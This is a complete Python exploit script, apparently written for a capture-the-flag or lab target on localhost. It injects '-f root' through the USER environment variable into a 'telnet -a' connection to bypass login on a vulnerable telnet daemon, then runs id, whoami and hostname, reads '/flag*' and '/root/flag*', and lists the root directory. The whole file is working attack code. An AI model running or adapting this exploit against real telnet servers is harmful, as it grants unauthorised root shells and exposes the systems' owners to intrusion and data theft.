#!/usr/bin/env python3
"""Run telnet exploit with PTY"""
import os, time, pty, subprocess

master_fd, slave_fd = pty.openpty()

env = os.environ.copy()
env["USER"] = "-f root"

proc = subprocess.Popen(
    ["telnet", "-a", "127.0.0.1", "12345"],
    stdin=slave_fd,
    stdout=slave_fd,
    stderr=slave_fd,
    env=env,
    close_fds=True,
)
os.close(slave_fd)

# Wait for shell
time.sleep(5)

output = b""
# Read initial output
while True:
    try:
        chunk = os.read(master_fd, 4096)
        if not chunk:
            break
        output += chunk
    except:
        break

# Send commands
for cmd in [b"id\n", b"whoami\n", b"hostname\n", 
            b"cat /flag* /root/flag* 2>/dev/null\n",
            b"ls -la /\n", b"exit\n"]:
    os.write(master_fd, cmd)
    time.sleep(1)
    while True:
        try:
            chunk = os.read(master_fd, 4096)
            if not chunk:
                break
            output += chunk
        except:
            break

os.close(master_fd)
proc.wait()

print(output.decode(errors='replace'))